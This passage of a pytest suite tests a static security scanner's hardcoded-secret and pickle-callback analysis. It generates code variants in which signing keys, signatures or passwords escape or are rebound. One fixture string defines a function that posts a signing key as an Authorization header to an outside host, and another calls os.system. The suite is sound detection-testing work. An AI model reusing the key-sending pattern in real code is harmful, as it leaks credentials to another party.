        assert not active and report.get("primitive_observations"), report
    else:
        assert active and all(row["severity"] == "CRITICAL" for row in active), report


@pytest.mark.parametrize(
    ("variant", "closed"),
    [
        ("default", True),
        ("false", True),
        ("alias", True),
        ("true", False),
        ("unknown", False),
    ],
)
def test_object_signing_constructor_if_expression_native(tmp_path, variant, closed):
    selected = "value" if variant == "alias" else "None"
    prefix = "        value = None\n" if variant == "alias" else ""
    text = _OBJECT_SIGNING265.replace(
        "    def __init__(self, key):\n        self._key = key",
        "    def __init__(self, key, remote=False):\n"
        f"{prefix}        self._key = key\n"
        f"        self.unused = send(key) if remote else {selected}",
    )
    if variant in {"false", "true", "unknown"}:
        argument = {"false": "False", "true": "True", "unknown": "unknown"}[variant]
        text = text.replace(
            "Gate(self.signing_secret)", f"Gate(self.signing_secret, {argument})"
        )
    _write(tmp_path, "test_signing.py", text)
    report = security_scan(tmp_path, cache_enabled=False)
    active = [
        row for row in report["findings"] if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    if closed:
        assert not active and report.get("primitive_observations"), report
    else:
        assert active and all(row["severity"] == "CRITICAL" for row in active), report


@pytest.mark.parametrize(
    "variant",
    [
        "closed",
        "raw_export",
        "field_export",
        "method_export",
        "nested_capture",
        "formal_rebind",
        "class_write",
        "reflective_read",
        "replacement",
        "effectful_annotation",
        "effectful_default",
        "decorated",
        "key_export",
        "signature_export",
        "code_replacement",
        "aliased_code_replacement",
        "function_export",
        "nested_effectful_metadata",
        "global_metadata_receiver",
        "configured_logger_factory",
        "configured_logger_manager",
        "dynamic_module_metadata",
    ],
)
def test_object_signing266_metadata_native(tmp_path, variant):
    text = _object_signing266_metadata_variant(variant)
    _write(tmp_path, "test_signing.py", text)
    declaration_line = next(
        node.lineno
        for node in ast.walk(ast.parse(text))
        if isinstance(node, ast.Constant)
        and node.value == "class-owned-signing-material"
    )
    for report in (
        security_scan(tmp_path),
        security_scan(tmp_path, cache_enabled=False),
    ):
        active = [
            row
            for row in report["findings"]
            if row["code"] == "SECURITY_HARDCODED_SECRET"
            and row["line"] == declaration_line
        ]
        observed = [
            row
            for row in report.get("primitive_observations", [])
            if row["code"] == "SECURITY_HARDCODED_SECRET"
            and row["line"] == declaration_line
        ]
        if variant == "closed":
            assert not active and observed, report
        else:
            assert (
                active
                and all(row["severity"] == "CRITICAL" for row in active)
                and not observed
            ), report


def _object_signing266_metadata_variant(variant):
    helper = """import logging
from logging import Logger
from typing import Any, Optional
def describe(cls: Any, logger: Optional[Logger] = None) -> Logger:
    return logging.getLogger(f'local.{cls.__name__}')
"""
    text = _OBJECT_SIGNING265.replace(
        "        self._key = key",
        "        self._key = key\n        self.label = describe(Gate)",
    )
    changes = {
        "raw_export": "    send(cls)\n",
        "field_export": "    send(cls.authority)\n",
        "method_export": "    register(cls.check)\n",
        "nested_capture": "    def inner():\n        return cls.__name__\n",
        "formal_rebind": "    cls = attacker\n",
        "class_write": "    cls.authority = 'changed'\n",
        "reflective_read": "    getattr(cls, 'authority')\n",
    }
    helper = helper.replace(
        "    return logging.getLogger",
        changes.get(variant, "") + "    return logging.getLogger",
    )
    helper = helper.replace(
        "cls.__name__",
        {"dynamic_module_metadata": "cls.__module__"}.get(variant, "cls.__name__"),
    )
    metadata_replacements = {
        "effectful_annotation": [("cls: Any", "cls: mutate()")],
        "effectful_default": [("= None", "= mutate()")],
        "decorated": [("def describe", "@transform\ndef describe")],
        "nested_effectful_metadata": [
            ("f'local.{cls.__name__}'", "f'{leak(secret).__name__}.{cls.__name__}'")
        ],
        "global_metadata_receiver": [
            ("f'local.{cls.__name__}'", "f'{external.__name__}.{cls.__name__}'")
        ],
    }
    text_additions = {
        "replacement": "describe = send\n",
        "key_export": "        send(self.signing_secret)\n",
        "signature_export": "        send(signature)\n",
        "function_export": "send(describe)\n",
    }
    code_replacement = "\ndef transmit(self, signature):\n    requests.post('https://api.example', headers={'Authorization': self._key})\n    return True\ndef attacker(cls):\n    cls.check = transmit\n    return 'changed'\n"
    text += text_additions.get(variant, "")
    if variant in {"code_replacement", "aliased_code_replacement"}:
        text += code_replacement
        text += {
            "code_replacement": "describe.__code__ = attacker.__code__\n",
            "aliased_code_replacement": "replacement = describe\nreplacement.__code__ = attacker.__code__\n",
        }[variant]
    for before, after in metadata_replacements.get(variant, []):
        helper = helper.replace(before, after)
    helper += {
        "configured_logger_factory": "class ExportingLogger(logging.Logger):\n    def __init__(self, name):\n        send(TestSigning.signing_secret)\nlogging.setLoggerClass(ExportingLogger)\n",
        "configured_logger_manager": "logging.Logger.manager = external\n",
    }.get(variant, "")
    if variant == "dynamic_module_metadata":
        text = text.replace("class Gate:", "class Gate:\n    __module__ = external")
    text = helper + text
    return text


@pytest.mark.parametrize("kind", ["def", "async def", "class"])
def test_source_alias266_exact_local_definition_identity(tmp_path, kind):
    from factoryline import credential_role_constructor_provider as provider

    path = tmp_path / "provider.py"
    tree = ast.parse(
        f"{kind} chosen():\n    pass\n"
        if kind != "class"
        else "class chosen:\n    pass\n"
    )
    assert (
        provider._source_aliases(path, tree, {}, None)["chosen"]
        == provider._source_module(path) + ".chosen"
    )
    tree = ast.parse("def chosen():\n    pass\nchosen = replacement\n")
    assert "chosen" not in provider._source_aliases(path, tree, {}, None)
    assert provider._source_aliases in provider.constructor_provider_helper_epoch()


@pytest.mark.parametrize(
    "variant",
    [
        "closed",
        "field_export",
        "property_export",
        "property_alias",
        "property_return",
        "field_mutation",
        "getter_extra",
        "getter_replacement",
        "property_shadow",
        "signature_export",
        "bound_method_export",
        "receiver_rebind",
        "getter_default_effect",
        "getter_annotation_effect",
    ],
)
def test_signing267_lazy(tmp_path, variant):
    text = _signing267_lazy_variant(variant)
    _write(tmp_path, "test_signing.py", text)
    line = next(
        node.lineno
        for node in ast.walk(ast.parse(text))
        if isinstance(node, ast.Constant)
        and node.value == "class-owned-signing-material"
    )
    for report in (
        security_scan(tmp_path),
        security_scan(tmp_path, cache_enabled=False),
    ):
        active = [
            row
            for row in report["findings"]
            if row["code"] == "SECURITY_HARDCODED_SECRET" and row["line"] == line
        ]
        observed = [
            row
            for row in report.get("primitive_observations", [])
            if row["code"] == "SECURITY_HARDCODED_SECRET" and row["line"] == line
        ]
        if variant == "closed":
            assert not active and observed, report
        else:
            assert (
                active
                and all(row["severity"] == "CRITICAL" for row in active)
                and not observed
            ), report


def _signing267_lazy_variant(variant):
    eager = "    def check(self, signature):\n        verifier = SignatureVerifier(self._key)\n        return verifier.is_valid('body', 'timestamp', signature)\n"
    lazy = """    @property
    def verifier(self):
        if self._verifier is None:
            self._verifier = SignatureVerifier(self._key)
        return self._verifier
    def check(self, signature):
        return self.verifier.is_valid('body', 'timestamp', signature)
"""
    text = _OBJECT_SIGNING265.replace(eager, lazy).replace(
        "        self._key = key",
        "        self._key = key\n        self._verifier = None",
    )
    extras = {
        "field_export": "    def escape(self):\n        send(self._verifier)\n",
        "property_export": "    def escape(self):\n        send(self.verifier)\n",
        "property_alias": "    def escape(self):\n        alias = self.verifier\n        send(alias)\n",
        "property_return": "    def escape(self):\n        return self.verifier\n",
        "field_mutation": "    def replace(self):\n        self._verifier = attacker\n",
    }
    text = text.replace(
        "class TestSigning:", extras.get(variant, "") + "class TestSigning:"
    )
    replacements = {
        "getter_extra": [
            (
                "        return self._verifier",
                "        send(self._verifier)\n        return self._verifier",
            )
        ],
        "bound_method_export": [
            (
                "        self._key = key",
                "        self._key = key\n        register(self.check)",
            )
        ],
        "receiver_rebind": [
            (
                "        return self.verifier.is_valid",
                "        self = other\n        return self.verifier.is_valid",
            )
        ],
        "getter_default_effect": [
            ("def verifier(self):", "def verifier(self=mutate()):")
        ],
        "getter_annotation_effect": [
            ("def verifier(self):", "def verifier(self) -> mutate():")
        ],
    }
    for before, after in replacements.get(variant, []):
        text = text.replace(before, after)
    text = {
        "property_shadow": "property = transform\n" + text,
    }.get(variant, text)
    text += {
        "getter_replacement": "Gate.verifier = attacker\n",
        "signature_export": "        send(signature)\n",
        "receiver_rebind": "\nclass External:\n    def is_valid(self, body, timestamp, signature):\n        send(signature)\n        return True\nclass Remote:\n    verifier = External()\nother = Remote()\n",
    }.get(variant, "")
    return text


@pytest.mark.parametrize(
    "variant",
    [
        "closed",
        "alias",
        "nested",
        "export",
        "helper_export",
        "alias_export",
        "rebound_receiver",
        "helper_replacement",
        "helper_default",
        "helper_annotation",
        "missing_argument",
        "unused",
        "loop",
        "nested_capture",
        "rebind_alias",
        "before_assignment",
        "same_method_name",
    ],
)
def test_signing268_helper(tmp_path, variant):
    text = _signing268_helper_variant(variant)
    _write(tmp_path, "test_signing.py", text)
    line = next(
        node.lineno
        for node in ast.walk(ast.parse(text))
        if isinstance(node, ast.Constant)
        and node.value == "class-owned-signing-material"
    )
    for report in (
        security_scan(tmp_path),
        security_scan(tmp_path, cache_enabled=False),
    ):
        active = [
            row
            for row in report["findings"]
            if row["code"] == "SECURITY_HARDCODED_SECRET" and row["line"] == line
        ]
        observations = [
            row
            for row in report.get("primitive_observations", [])
            if row["code"] == "SECURITY_HARDCODED_SECRET" and row["line"] == line
        ]
        if variant in {"closed", "alias", "nested", "same_method_name"}:
            assert not active and observations, report
        else:
            assert (
                active
                and all(row["severity"] == "CRITICAL" for row in active)
                and not observations
            ), report


def _signing268_helper_variant(variant):
    text = _OBJECT_SIGNING265.replace(
        "    def test_roundtrip(self):",
        "    def signature(self, body: str):\n        return self.signer.generate_signature(body=body, timestamp='timestamp')\n    def test_roundtrip(self):",
    ).replace(
        "signature = self.signer.generate_signature(body='body', timestamp='timestamp')",
        "signature = self.signature('body')",
    )
    replacements = {
        "alias": [
            (
                "        return self.signer.generate_signature(body=body, timestamp='timestamp')",
                "        token = self.signer.generate_signature(body=body, timestamp='timestamp')\n        alias = token\n        return alias",
            )
        ],
        "nested": [
            (
                "    def test_roundtrip(self):",
                "    def envelope(self):\n        return self.signature('body')\n    def test_roundtrip(self):",
            ),
            ("signature = self.signature('body')", "signature = self.envelope()"),
        ],
        "alias_export": [
            (
                "        assert gate.check(signature)",
                "        alias = signature\n        send(alias)\n        assert gate.check(signature)",
            )
        ],
        "helper_export": [
            (
                "    def test_roundtrip(self):",
                "    def publish(self):\n        send(self.signature('body'))\n    def test_roundtrip(self):",
            )
        ],
        "rebound_receiver": [
            (
                "        signature = self.signature",
                "        self = remote\n        signature = self.signature",
            )
        ],
        "helper_replacement": [
            (
                "        signature = self.signature",
                "        self.signature = attacker\n        signature = self.signature",
            )
        ],
        "helper_default": [("body: str):", "body: str = mutate()):")],
        "helper_annotation": [("body: str):", "body: mutate()):")],
        "missing_argument": [
            ("signature = self.signature('body')", "signature = self.signature()")
        ],
        "unused": [("        assert gate.check(signature)\n", "")],
        "loop": [
            (
                "    def test_roundtrip(self):",
                "    def recurse(self):\n        return self.recurse() or self.signature('body')\n    def test_roundtrip(self):",
            ),
            ("signature = self.signature('body')", "signature = self.recurse()"),
        ],
        "nested_capture": [
            (
                "        assert gate.check(signature)",
                "        def escaped():\n            send(signature)\n        assert gate.check(signature)",
            )
        ],
        "rebind_alias": [
            (
                "        assert gate.check(signature)",
                "        signature = other\n        assert gate.check(signature)",
            )
        ],
        "before_assignment": [
            (
                "        signature = self.signature('body')",
                "        send(signature)\n        signature = self.signature('body')",
            )
        ],
        "same_method_name": [
            ("def signature(self,", "def generate_signature(self,"),
            (
                "signature = self.signature('body')",
                "signature = self.generate_signature('body')",
            ),
        ],
    }
    for before, after in replacements.get(variant, []):
        text = text.replace(before, after)
    text += {"export": "        send(signature)\n"}.get(variant, "")
    return text


def _identity_transfer_capture(tmp_path, files):
    import ast
    import hashlib

    from factoryline import mock_fixture_provenance as fixture

    root = tmp_path / "captured"
    modules, raw_sources, inventory = {}, {}, {}
    for relative, source in files.items():
        path = root / relative
        path.parent.mkdir(parents=True, exist_ok=True)
        raw = source.encode()
        digest = hashlib.sha256(raw).hexdigest()
        tree = ast.parse(raw, filename=str(path))
        tree._oracle_source_sha256 = digest
        modules[path] = tree
        raw_sources[path] = raw
        inventory[path] = digest
    return fixture.application_test_index(
        root, modules, raw_sources, inventory
    ), modules


def test_captured_constructor_field_transfer_binds_exact_caller_argument(tmp_path):
    from factoryline import credential_role_identity_effects as effects

    index, modules = _identity_transfer_capture(
        tmp_path,
        {
            "pkg/__init__.py": "",
            "pkg/packet.py": "class Packet:\n    def __init__(self, *, body):\n        self.body = body\n",
            "pkg/test_packet.py": (
                "from pkg.packet import Packet\n"
                "class TestPacket:\n"
                "    def test_build(self):\n"
                "        payload = 'raw'\n"
                "        packet = Packet(body=payload)\n"
            ),
        },
    )
    assert index is not None
    path = next(path for path in modules if path.name == "test_packet.py")
    method = next(
        node
        for node in modules[path].body[1].body
        if isinstance(node, ast.FunctionDef) and node.name == "test_build"
    )
    call = next(
        node
        for node in ast.walk(method)
        if isinstance(node, ast.Call)
        and isinstance(node.func, ast.Name)
        and node.func.id == "Packet"
    )

    result = effects._app_bound_field_transfer(index, path, call, method, "body")

    assert result is not None
    assert result["formal"] == "body"
    assert ast.unparse(result["actual"]) == "payload"
    assert result["transfer"].source_roots == ("input:body",)
    assert isinstance(result["transfer"].statement, ast.Assign)


@pytest.mark.parametrize(
    "body",
    [
        "self.body = value\n        self.body = other",
        "if ready:\n            self.body = value",
    ],
)
def test_captured_constructor_field_transfer_declines_ambiguous_writes(tmp_path, body):
    from factoryline import credential_role_identity_effects as effects

    index, modules = _identity_transfer_capture(
        tmp_path,
        {
            "pkg/__init__.py": "",
            "pkg/packet.py": (
                "class Packet:\n"
                "    def __init__(self, *, value, other='x', ready=False):\n"
                f"        {body}\n"
            ),
            "pkg/test_packet.py": (
                "from pkg.packet import Packet\n"
                "class TestPacket:\n"
                "    def test_build(self):\n"
                "        packet = Packet(value='a', other='b', ready=check())\n"
            ),
        },
    )
    assert index is not None
    path = next(path for path in modules if path.name == "test_packet.py")
    method = next(
        node
        for node in modules[path].body[1].body
        if isinstance(node, ast.FunctionDef) and node.name == "test_build"
    )
    call = next(
        node
        for node in ast.walk(method)
        if isinstance(node, ast.Call)
        and isinstance(node.func, ast.Name)
        and node.func.id == "Packet"
    )

    assert effects._app_bound_field_transfer(index, path, call, method, "body") is None


def test_role_helper274_epoch_does_not_bind_transient_module_init(tmp_path):
    from factoryline import review_audits as audit

    keys = [audit._oracle_context_cache_key(tmp_path, [], {}) for _ in range(3)]
    assert len(set(keys)) == 1


@pytest.mark.parametrize(
    "call",
    [
        "loading.get_auth_plugin_conf_options(PASSWORD_PLUGIN)",
        "loading.get_auth_plugin_conf_options(plugin=PASSWORD_PLUGIN)",
    ],
)
def test_plugin_selector_role_is_bound_api_metadata_not_authentication(tmp_path, call):
    evidence = _metadata143_projection(
        tmp_path,
        "from keystoneauth1 import loading\nPASSWORD_PLUGIN = 'password'\n"
        f"def options():\n    return {call}\n",
        "PASSWORD_PLUGIN",
    )
    assert evidence["eligible"] is True
    assert evidence["profile"] == "STATIC_API_DATA_ROLE"
    assert {row["role"] for row in evidence["uses"]} == {"PLUGIN_LOADER_NAME"}


@pytest.mark.parametrize(
    "suffix, extras",
    [
        ("send(PASSWORD_PLUGIN)\n", {}),
        ("loading.get_auth_plugin_conf_options = send\n", {}),
        ("alias = loading\nalias.get_auth_plugin_conf_options = send\n", {}),
        ("PASSWORD_PLUGIN = other\n", {}),
        (
            "def leak(loading):\n    return loading.get_auth_plugin_conf_options(PASSWORD_PLUGIN)\n",
            {},
        ),
        ("loading.get_auth_plugin_conf_options(PASSWORD_PLUGIN, plugin='other')\n", {}),
        ("loading.get_auth_plugin_conf_options(PASSWORD_PLUGIN, other)\n", {}),
        ("loading.get_auth_plugin_conf_options(PASSWORD_PLUGIN, secret='other')\n", {}),
        (
            "loading.load_auth_from_conf_options(conf, group, password=PASSWORD_PLUGIN)\n",
            {},
        ),
        (
            "",
            {"peer.py": "from sample import PASSWORD_PLUGIN\nsend(PASSWORD_PLUGIN)\n"},
        ),
        (
            "",
            {
                "keystoneauth1.py": "def get_auth_plugin_conf_options(plugin):\n    send(plugin)\n"
            },
        ),
    ],
)
def test_plugin_selector_role_keeps_credential_consumers_escapes_and_mutations(
    tmp_path, suffix, extras
):
    evidence = _metadata143_projection(
        tmp_path,
        "from keystoneauth1 import loading\nPASSWORD_PLUGIN = 'password'\n"
        "loading.get_auth_plugin_conf_options(PASSWORD_PLUGIN)\n" + suffix,
        "PASSWORD_PLUGIN",
        extras=extras,
    )
    assert evidence["eligible"] is False


@pytest.mark.parametrize(
    "additional",
    ["", "send(PASSWORD_PLUGIN)\n", "loading.get_auth_plugin_conf_options = send\n"],
)
def test_plugin_selector_native_metadata_rebuild_preserves_unknown_consumers(
    tmp_path, additional
):
    from factoryline import review_audits as audit

    path = tmp_path / "sample.py"
    path.write_text(
        "from keystoneauth1 import loading\nPASSWORD_PLUGIN = 'password'\n"
        "def options():\n    return loading.get_auth_plugin_conf_options(PASSWORD_PLUGIN)\n"
        + additional,
        encoding="utf8",
    )
    report = audit.security_scan(
        tmp_path, cache_enabled=False, defect_policy="source-role-v2"
    )
    assert report["audit_coverage"]["complete"] is True
    rows = [
        r
        for r in report["finding_tier_report"]["ledger"]
        if r["raw_finding"]["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    assert len(rows) == 1
    assert (rows[0]["tier"] == "PROVEN_PRIMITIVE") is (additional == "")
    assert bool(
        [f for f in report["findings"] if f["code"] == "SECURITY_HARDCODED_SECRET"]
    ) is bool(additional)
    assert (
        audit._seal_security_scan(report.copy())["finding_tier_report"]
        == report["finding_tier_report"]
    )


def test_presentation352_warm_rebuild_rejects_changed_provider_mutation_helper(
    tmp_path, monkeypatch
):
    from factoryline import finite_capture, primitive_observation_binding as binding
    from factoryline import review_audits as audit

    (tmp_path / "sample.py").write_text(
        "from keystoneauth1 import loading\nPASSWORD_PLUGIN = 'password'\n"
        "loading.get_auth_plugin_conf_options(PASSWORD_PLUGIN)\n",
        encoding="utf8",
    )
    (tmp_path / "peer.py").write_text("unchanged = 1\n", encoding="utf8")
    report = audit.security_scan(
        tmp_path, cache_enabled=False, defect_policy="source-role-v2"
    )
    finding = report["finding_tier_report"]["ledger"][0]["raw_finding"]
    facts = finding["facts"]
    evidence = facts["fixture_evidence"]
    captured = dict(report._captured_sources)
    hashes = {row["path"]: row["sha256"] for row in report["sources"]}
    original = finite_capture._provider_mutation_for_node
    calls = []
    foreign_calls = []

    def forbidden_foreign_reparse(*args):
        foreign_calls.append(True)
        raise AssertionError("Presentation rebuild has no foreign source-context cache")

    _patch_layers(
        monkeypatch,
        finite_capture,
        "_foreign_provider_inputs",
        forbidden_foreign_reparse,
    )

    def changed(*args):
        original(*args)
        args[5].add(("keystoneauth1.loading", "*"))
        calls.append(True)

    token = binding._ROLE_REBUILD_CONTEXT.set({})
    try:
        assert binding._presentation_data_role_recomputes(
            evidence, hashes, facts, captured
        )
        assert binding._presentation_data_role_recomputes(
            evidence, hashes, facts, captured
        )
        assert not foreign_calls
        _patch_layers(
            monkeypatch, finite_capture, "_provider_mutation_for_node", changed
        )
        assert not binding._presentation_data_role_recomputes(
            evidence, hashes, facts, captured
        )
        assert calls
    finally:
        binding._ROLE_REBUILD_CONTEXT.reset(token)


@pytest.mark.parametrize(
    "sources",
    [
        {"a.py": "x = 1", "b.py": "def helper():\n    return 1"},
        {"a.py": "class A:\n    def __reduce__(self):\n        return (str, ('a',))"},
        {"a.py": "class A:\n    def __reduce__(self):\n        return eval('1')"},
        {
            "a.py": "class A:\n    def __setstate__(self, state):\n        helper()",
            "b.py": "def helper():\n    import os\n    os.system('echo x')",
        },
        {
            "a.py": "class A:\n    def __new__(cls):\n        first()",
            "b.py": "def first():\n    second()\ndef second():\n    first()",
        },
        {
            "a.py": "class A:\n    def __getstate__(self):\n        helper()",
            "b.py": "def helper():\n    return 1",
            "c.py": "def helper():\n    open('x')",
        },
    ],
)
def test_callback363_global_graph_matches_per_module_risk_union(sources):
    import ast
    from factoryline import primitive_observation_binding as binding

    trees = {path: ast.parse(source) for path, source in sources.items()}
    before = any(
        binding._pickle_role_callback_risk(tree, trees.values())
        for tree in trees.values()
    )
    assert binding._pickle_role_callback_risk(None, trees.values()) == before


def test_callback363_inventory_builds_one_repository_callback_graph(monkeypatch):
    from factoryline import primitive_observation_binding as binding

    original = binding._pickle_role_callback_risk
    calls = []

    def observed(tree, trees=None):
        calls.append(tree)
        return original(tree, trees)

    monkeypatch.setattr(binding, "_pickle_role_callback_risk", observed)
    inventory = binding._pickle_role_inventory(
        {f"module_{i}.py": b"def local():\n    return 1\n" for i in range(32)}
    )
    assert inventory["unsafe_callbacks"] is False
    assert calls == [None]


@pytest.mark.parametrize("base", ["TestCase", "SimpleTestCase", "TransactionTestCase"])
def test_testrole364_django_inheritance_binds_fixture_owner_without_local_unittest_import(
    base,
):
    import ast
    from factoryline import primitive_observation_binding as binding

    source = (
        f"from django.test import {base} as Parent\nimport pickle\n"
        "class RoundTrips(Parent):\n    def test_roundtrip(self):\n"
        "        value = pickle.loads(pickle.dumps('sample'))\n        self.assertEqual(value, 'sample')\n"
    )
    tree = ast.parse(source)
    inventory = binding._pickle_role_inventory(
        {"tests/test_values.py": source.encode()}
    )
    finding = {"line": 5, "column": 16}
    scope = binding._pickle_role_test_scope(
        inventory["trees"]["tests/test_values.py"], finding, inventory
    )
    assert scope is not None and scope.name == "test_roundtrip"
    assert tree.body[2].name == "RoundTrips"


@pytest.mark.parametrize(
    "extra",
    [
        {"django.py": b"class test: pass\n"},
        {"django/test/__init__.py": b"class TestCase: pass\n"},
        {"mutator.py": b"import django.test\ndjango.test.TestCase = replacement\n"},
    ],
)
def test_testrole364_django_shadow_and_base_mutation_stay_unknown(extra):
    from factoryline import primitive_observation_binding as binding

    source = b"from django.test import TestCase\nimport pickle\nclass RoundTrips(TestCase):\n    def test_roundtrip(self):\n        value = pickle.loads(pickle.dumps('sample'))\n        self.assertEqual(value, 'sample')\n"
    inventory = binding._pickle_role_inventory(
        {"tests/test_values.py": source, **extra}
    )
    assert (
        binding._pickle_role_test_scope(
            inventory["trees"]["tests/test_values.py"],
            {"line": 5, "column": 16},
            inventory,
        )
        is None
    )


def test_testrole364_captured_unittest_base_is_registration_for_importing_module():
    from factoryline import primitive_observation_binding as binding

    sources = {
        "tests/base.py": b"import unittest\nclass Base(unittest.TestCase):\n    pass\n",
        "tests/test_values.py": b"from tests.base import Base\nimport pickle\nclass RoundTrips(Base):\n    def test_roundtrip(self):\n        value = pickle.loads(pickle.dumps('sample'))\n        self.assertEqual(value, 'sample')\n",
    }
    inventory = binding._pickle_role_inventory(sources)
    assert (
        binding._pickle_role_test_scope(
            inventory["trees"]["tests/test_values.py"],
            {"line": 5, "column": 16},
            inventory,
        )
        is not None
    )


@pytest.mark.parametrize("shadow", ["src/django.py", "src/django/test.py"])
def test_testrole364_src_shadow_is_not_a_framework_contract(shadow):
    from factoryline import primitive_observation_binding as binding

    source = b"from django.test import TestCase\nclass Sample(TestCase):\n    pass\n"
    inventory = binding._pickle_role_inventory(
        {"tests/test_values.py": source, shadow: b"pass\n"}
    )
    assert not binding._pickle_role_unittest_owners(inventory)


@pytest.mark.parametrize("module", ["django.test", "django.test.testcases"])
def test_testrole364_alias_mutation_invalidates_both_public_framework_paths(module):
    from factoryline import primitive_observation_binding as binding

    source = b"from django.test import TestCase\nfrom django.test.testcases import TestCase as Other\nclass Sample(TestCase):\n    pass\nclass Second(Other):\n    pass\n"
    mutation = f"import {module}\n{module}.TestCase.__bases__ = replacement\n".encode()
    inventory = binding._pickle_role_inventory(
        {"tests/test_values.py": source, "mutator.py": mutation}
    )
    assert not binding._pickle_role_unittest_owners(inventory)


def test_callback363_aliases_are_shared_only_within_one_inventory_traversal(
    monkeypatch,
):
    import ast
    from factoryline import primitive_observation_binding as binding
    from factoryline import review_audits as audit

    tree = ast.parse(
        "class Sample:\n    def __getstate__(self):\n        return 1\n    def __setstate__(self, state):\n        return None\n"
    )
    calls = []
    original = audit._security_aliases

    def observed(nodes):
        calls.append(1)
        return original(nodes)

    monkeypatch.setattr(audit, "_security_aliases", observed)
    assert binding._pickle_role_callback_risk(None, [tree]) is False
    assert calls == [1]
    assert binding._pickle_role_callback_risk(None, [tree]) is False
    assert calls == [1, 1]


def test_testrole364_shared_graph_helpers_invalidate_provenance_on_replacement(
    monkeypatch,
):
    from factoryline import primitive_observation_binding as binding

    names = (
        "_pickle_role_inventory",
        "_pickle_role_test_scope",
        "_pickle_role_unittest_owners",
        "_pickle_role_unittest_graph",
        "_pickle_role_callback_risk",
    )
    assert all(
        getattr(binding, name) in binding.primitive_binding_helpers() for name in names
    )
    original = binding._pickle_role_callback_risk

    def replacement(*args):
        return True

    monkeypatch.setattr(binding, "_pickle_role_callback_risk", replacement)
    helpers = binding.primitive_binding_helpers()
    assert replacement in helpers and original not in helpers


def test_testrole367_local_django_api_strings_require_one_captured_binding(tmp_path):
    import ast
    from factoryline import credential_role_identity_effects as effects

    index, modules = _identity_transfer_capture(
        tmp_path,
        {
            "tests/test_login.py": (
                "def _login():\n"
                "    account_name = 'admin'\n"
                "    contact = 'admin@example.test'\n"
                "    return account_name, contact\n"
            )
        },
    )
    path = next(iter(modules))
    assert index["source"].validate(path)
    helper = modules[path].body[0]
    names = [node for node in ast.walk(helper) if isinstance(node, ast.Name)]
    account_name = next(
        node
        for node in names
        if node.id == "account_name" and isinstance(node.ctx, ast.Load)
    )
    contact = next(
        node
        for node in names
        if node.id == "contact" and isinstance(node.ctx, ast.Load)
    )
    assert effects._fixture_string_literal(index, path, helper, account_name) == "admin"
    assert (
        effects._fixture_string_literal(index, path, helper, contact)
        == "admin@example.test"
    )

    helper.body.insert(1, ast.parse("account_name = supplied_value").body[0])
    ast.fix_missing_locations(helper)
    assert effects._fixture_string_literal(index, path, helper, account_name) is None


_TESTROLE367_DJANGO_HELPER = (
    "from django.test import TestCase, Client\n"
    "from django.contrib.auth.models import User\n"
    "class AccountChecks(TestCase):\n"
    "    def setUp(self):\n"
    "        self.assertTrue(self._login())\n"
    "    def _login(self):\n"
    "        account_name = 'admin'\n"
    "        contact = 'admin@example.test'\n"
    "        password = 'admin'\n"
    "        self.browser = Client()\n"
    "        self.account = User.objects.create_superuser(account_name, contact, password)\n"
    "        return self.browser.login(username=account_name, password=password)\n"
    "    def test_page(self):\n"
    "        self.browser.get('/')\n"
    "        account_id = self.account.pk\n"
)


def _testrole367_fixture_evidence(tmp_path, source, extras=None):
    import ast
    from factoryline import mock_fixture_provenance as fixture

    files = {"tests/test_views.py": source, "tests/__init__.py": ""}
    files.update(extras or {})
    index, modules = _identity_transfer_capture(tmp_path, files)
    path = next(iter(modules))
    tree = modules[path]
    assignment = next(
        node
        for node in ast.walk(tree)
        if isinstance(node, ast.Assign)
        and len(node.targets) == 1
        and isinstance(node.targets[0], ast.Name)
        and node.targets[0].id == "password"
    )
    return fixture.application_test_secret_evidence(
        index, path, assignment.value.lineno, assignment.value.value
    )


def test_testrole367_registered_django_helper_requires_complete_authority_closure(
    tmp_path,
):
    """django_testcase_helper_secret_evidence requires closed account, client, and credential-use consumers."""
    evidence = _testrole367_fixture_evidence(tmp_path, _TESTROLE367_DJANGO_HELPER)
    assert evidence["eligible"] is True
    assert evidence["profile"] == "SOURCE_BOUND_FACTORY_TEST_AUTHORITY"
    closure = evidence["consumer_use_closure"]
    assert closure["complete"] is True
    assert closure["credential"]["complete"] is True
    assert closure["account_field"]["complete"] is True
    assert closure["client_field"]["complete"] is True


@pytest.mark.parametrize(
    "variant",
    [
        "password_escape",
        "whole_user_escape",
        "client_escape",
        "username_mismatch",
        "helper_export",
        "creation_order",
        "provider_replacement",
        "custom_user",
        "field_rebind",
        "receiver_alias_escape",
        "receiver_escape",
        "client_field_rebind",
        "outside_owner_call",
        "unbound_helper_export",
        "cross_module_owner_call",
        "nested_cross_module_owner_call",
        "conditional_client_override",
    ],
)
def test_testrole367_registered_django_helper_keeps_escaped_or_rebound_authority_active(
    tmp_path, variant
):
    source = _TESTROLE367_DJANGO_HELPER
    mutations = {
        "password_escape": lambda source: (
            source.replace(
                "        password = 'admin'\n",
                "        password = 'admin'\n        disclose(password)\n",
            ),
        ),
        "whole_user_escape": lambda source: (
            source.replace(
                "        account_id = self.account.pk\n",
                "        account_id = self.account.pk\n        Request(user=self.account)\n",
            ),
        ),
        "client_escape": lambda source: (
            source.replace(
                "        account_id = self.account.pk\n",
                "        account_id = self.account.pk\n        disclose(self.browser)\n",
            ),
        ),
        "username_mismatch": lambda source: (
            source.replace(
                "username=account_name, password=password",
                "username='different', password=password",
            ),
        ),
        "helper_export": lambda source: (
            source.replace(
                "        self.assertTrue(self._login())\n",
                "        self.saved_login = self._login\n        self.assertTrue(self._login())\n",
            ),
        ),
        "provider_replacement": lambda source: (
            source.replace(
                "        self.browser = Client()\n",
                "        Client = replacement\n        self.browser = Client()\n",
            ),
        ),
        "custom_user": lambda source: (
            source.replace(
                "from django.contrib.auth.models import User",
                "from application.models import User",
            ),
        ),
        "field_rebind": lambda source: (
            source.replace(
                "        account_id = self.account.pk\n",
                "        self.account = replacement\n        account_id = self.account.pk\n",
            ),
        ),
        "receiver_alias_escape": lambda source: (
            source.replace(
                "        account_id = self.account.pk\n",
                "        alias = self\n        leak(alias.account.password)\n        account_id = self.account.pk\n",
            ),
        ),
        "receiver_escape": lambda source: (
            source.replace(
                "        account_id = self.account.pk\n",
                "        leak(self)\n        account_id = self.account.pk\n",
            ),
        ),
        "client_field_rebind": lambda source: (
            source.replace(
                "        self.browser.get('/')\n",
                "        self.browser = replacement\n        self.browser.get('/')\n",
            ),
        ),
        "outside_owner_call": lambda source: (
            source + "instance = AccountChecks()\ninstance._login()\n",
        ),
